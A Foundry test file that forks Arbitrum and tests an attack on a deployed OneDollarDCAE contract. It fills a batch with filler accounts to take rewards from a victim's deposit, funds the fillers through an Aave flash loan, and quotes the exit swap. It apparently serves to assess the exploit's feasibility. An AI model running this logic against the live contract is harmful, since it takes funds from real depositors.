// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {Test} from "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IDCAE is IERC20 {
    function totalSupply() external view returns (uint256);
    function burn(uint256) external;
}
struct User {
    uint128 balance;
    uint128 wETH;
    uint64 investAmount;
    uint16 rewardRatio;
    uint64 burnTime;
    uint256 inBatch;
}
interface IOneDollarDCAE {
    function totalUsers() external view returns (uint64);
    function slippage() external view returns (uint16);
    function userInfo(address) external view returns (User memory);
    function getUsersInfo(uint256) external view returns (User[] memory);
    function depositUSDC(uint256 amount) external;
    function setInvestAmount(uint64 amount) external;
    function setRewardRatio(uint16 amount) external;
    function executeInvestment(uint256 batchNumber) external;
    function withdrawWETH() external;
    function withdrawUSDC() external;
    function burnForFee() external;
}

    interface ISwapRouter {
        struct ExactInputSingleParams {
            address tokenIn;
            address tokenOut;
            uint24 fee;
            address recipient;
            uint256 deadline;
            uint256 amountIn;
            uint256 amountOutMinimum;
            uint160 sqrtPriceLimitX96;
        }
        function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
    }

interface IOracle { function getTwap(uint32) external view returns (uint256); }
interface IAavePool {
    function flashLoanSimple(address receiverAddress, address asset, uint256 amount, bytes calldata params, uint16 referralCode) external;
    function FLASHLOAN_PREMIUM_TOTAL() external view returns (uint128);
}
interface IFlashLoanSimpleReceiver {
    function executeOperation(address asset, uint256 amount, uint256 premium, address initiator, bytes calldata params) external returns (bool);
}

contract Receiver is IFlashLoanSimpleReceiver {
    address constant AAVE = 0x794a61358D6845594F94dc1DB02A252b5b4814aD;
    address constant USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    function executeOperation(address asset, uint256 amount, uint256 premium, address, bytes calldata) external returns (bool) {
        require(msg.sender == AAVE, "not pool");
        IERC20(USDC).approve(AAVE, amount + premium);
        return true;
    }
    function go(uint256 amount) external {
        IAavePool(AAVE).flashLoanSimple(address(this), USDC, amount, "", 0);
    }
}

contract OneDollarFreshTest is Test {
    address constant MAIN = 0xA87619dEFaa9b63F5D78eA69a4fBAdEa7341347e;
    address constant USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant DCAE = 0x0c083720131a22F576815EE6a691C7Ed94E86Ab3;
    address constant ORACLE = 0xf0A358c3Eb979F7EFBb2Fd5F69899eaDaeC97d80;
    uint256 constant PIN = 536380990;

    IOneDollarDCAE main_;
    IDCAE dcae;
    IERC20 usdc;
    IERC20 weth;

    address victim = makeAddr("victim");
    address caller = makeAddr("attackerCaller");

    function setUp() public {
        vm.createSelectFork("https://arbitrum-one.public.blastapi.io", PIN);
        main_ = IOneDollarDCAE(MAIN);
        dcae = IDCAE(DCAE);
        usdc = IERC20(USDC);
        weth = IERC20(WETH);
    }

    function _approveDeposit(address user, uint256 amount) internal {
        vm.startPrank(user);
        usdc.approve(MAIN, type(uint256).max);
        vm.stopPrank();
        deal(USDC, user, amount);
        vm.prank(user);
        main_.depositUSDC(amount);
    }

    function test_live_state_and_revert() public {
        emit log_named_uint("fork_block", block.number);
        emit log_named_uint("fork_ts", block.timestamp);
        emit log_named_uint("totalUsers", main_.totalUsers());
        emit log_named_uint("slippage", main_.slippage());
        emit log_named_uint("usdc_bal_main", usdc.balanceOf(MAIN));
        emit log_named_uint("weth_bal_main", weth.balanceOf(MAIN));
        emit log_named_uint("dcae_supply", dcae.totalSupply());
        emit log_named_uint("twap", IOracle(ORACLE).getTwap(1800));
        User memory u = main_.userInfo(MAIN);
        emit log_named_uint("contract_user_wETH", u.wETH);
        User[] memory users = main_.getUsersInfo(1);
        emit log_named_uint("batch1_users_len", users.length);
        for (uint256 i; i < users.length; i++) {
            emit log_named_uint("batch1_balance", users[i].balance);
            emit log_named_uint("batch1_weth", users[i].wETH);
            emit log_named_uint("batch1_invest", users[i].investAmount);
        }
        vm.prank(caller);
        vm.expectRevert(bytes("No funds to invest"));
        main_.executeInvestment(1);
        emit log_named_string("executeInvestment_no_funds", "reverts as expected");
    }

    function test_dossier_victim_scenario_fresh() public {
        address[] memory fillers = new address[](27);
        for (uint256 i; i < 27; i++) {
            fillers[i] = makeAddr(string.concat("filler", vm.toString(i)));
            _approveDeposit(fillers[i], 1e6);
            vm.prank(fillers[i]);
            main_.setRewardRatio(1000);
        }
        _approveDeposit(victim, 1000e6);
        vm.prank(victim);
        main_.setInvestAmount(1000e6);
        uint256 contractWethBefore = weth.balanceOf(MAIN);
        uint256 callerDcaeBefore = dcae.balanceOf(caller);
        vm.prank(caller);
        main_.executeInvestment(1);
        uint256 wethReceived = weth.balanceOf(MAIN) - contractWethBefore;
        uint256 callerDcaeGain = dcae.balanceOf(caller) - callerDcaeBefore;
        User memory callerAfter = main_.userInfo(caller);
        uint256 callerCredit = callerAfter.wETH;
        vm.prank(caller);
        main_.withdrawWETH();
        User memory v = main_.userInfo(victim);
        emit log_named_uint("weth_received", wethReceived);
        emit log_named_uint("caller_weth_credit", callerCredit);
        emit log_named_uint("caller_dcae_gain", callerDcaeGain);
        emit log_named_uint("victim_weth_credited", v.wETH);
        emit log_named_uint("victim_balance", v.balance);
        emit log_named_uint("twap", IOracle(ORACLE).getTwap(1800));
        assertGt(callerCredit, 0);
        assertEq(v.balance, 0);
        assertLt(v.wETH, (wethReceived * 1000e6) / 1027e6);
    }

    function test_self_funded_loss_and_burn_recovery() public {
        address[] memory fillers = new address[](27);
        for (uint256 i; i < 27; i++) {
            fillers[i] = makeAddr(string.concat("sfiller", vm.toString(i)));
            _approveDeposit(fillers[i], 1e6);
            vm.prank(fillers[i]);
            main_.setRewardRatio(1000);
        }
        // attacker-controlled main depositor 1000 USDC
        address self = makeAddr("selfVictim");
        _approveDeposit(self, 1000e6);
        vm.prank(self);
        main_.setInvestAmount(1000e6);
        uint256 totalIn = 1027e6;
        uint256 contractWethBefore = weth.balanceOf(MAIN);
        uint256 callerDcaeBefore = dcae.balanceOf(caller);
        vm.prank(caller);
        main_.executeInvestment(1);
        uint256 wethReceived = weth.balanceOf(MAIN) - contractWethBefore;
        // withdraw all accounts' WETH credits
        vm.prank(caller); main_.withdrawWETH();
        vm.prank(self); main_.withdrawWETH();
        uint256 totalAttackerWeth = callerDcaeBefore >= 0 ? weth.balanceOf(caller) + weth.balanceOf(self) : 0;
        for (uint256 i; i < 27; i++) {
            vm.prank(fillers[i]); main_.withdrawWETH();
            totalAttackerWeth += weth.balanceOf(fillers[i]);
        }
        User memory contractUser = main_.userInfo(MAIN);
        // burn caller DCAE to see immediate recovery from contract's own wETH
        uint256 burnOut;
        uint256 cDcae = dcae.balanceOf(caller);
        if (cDcae > 0) {
            vm.startPrank(caller);
            dcae.approve(MAIN, type(uint256).max);
            uint256 wb = weth.balanceOf(caller);
            main_.burnForFee();
            burnOut = weth.balanceOf(caller) - wb;
            vm.stopPrank();
        }
        uint256 twap = IOracle(ORACLE).getTwap(1800);
        uint256 wethValueUsdc = (wethReceived * twap) / 1e18;
        emit log_named_uint("self_total_usdc_in", totalIn);
        emit log_named_uint("self_weth_received", wethReceived);
        emit log_named_uint("self_accounts_weth_out", totalAttackerWeth);
        emit log_named_uint("self_contract_own_weth", contractUser.wETH);
        emit log_named_uint("self_caller_burn_weth_out", burnOut);
        emit log_named_uint("self_twap", twap);
        emit log_named_uint("self_weth_value_at_twap_usdc", wethValueUsdc);
        assertLt(wethValueUsdc, totalIn, "self-funded wETH value below USDC input");
    }

    function test_aave_flashloan_27_usdc() public {
        Receiver r = new Receiver();
        deal(USDC, address(r), 0.02e6);
        uint256 fee = (27e6 * IAavePool(0x794a61358D6845594F94dc1DB02A252b5b4814aD).FLASHLOAN_PREMIUM_TOTAL()) / 10000;
        r.go(27e6);
        emit log_named_uint("flashloan_amount", 27e6);
        emit log_named_uint("flashloan_fee", fee);
        assertEq(usdc.balanceOf(address(r)), 0.02e6 - fee);
    }

    function test_exit_quotes_weth_to_usdc() public {
        ISwapRouter router = ISwapRouter(0xE592427A0AEce92De3Edee1F18E0157C05861564);
        uint256 amount = 54172955493407494; // caller reward from victim scenario at fresh pin
        deal(WETH, caller, amount);
        vm.startPrank(caller);
        weth.approve(address(router), type(uint256).max);
        uint256 out500 = router.exactInputSingle(ISwapRouter.ExactInputSingleParams({
            tokenIn: WETH, tokenOut: USDC, fee: 500, recipient: caller,
            deadline: block.timestamp, amountIn: amount, amountOutMinimum: 0, sqrtPriceLimitX96: 0
        }));
        emit log_named_uint("weth_in", amount);
        emit log_named_uint("usdc_out_fee500", out500);
        vm.stopPrank();
        // self-funded total attacker WETH after execution and max burn recovery is bounded by wethReceived
        uint256 wethRec = 666334015909071280;
        deal(WETH, caller, wethRec);
        vm.startPrank(caller);
        uint256 outSelf = router.exactInputSingle(ISwapRouter.ExactInputSingleParams({
            tokenIn: WETH, tokenOut: USDC, fee: 500, recipient: caller,
            deadline: block.timestamp, amountIn: wethRec, amountOutMinimum: 0, sqrtPriceLimitX96: 0
        }));
        emit log_named_uint("self_weth_in", wethRec);
        emit log_named_uint("self_usdc_out_fee500", outSelf);
        emit log_named_uint("self_usdc_loss_vs_1027", uint256(1027e6) - outSelf);
        vm.stopPrank();
    }
}
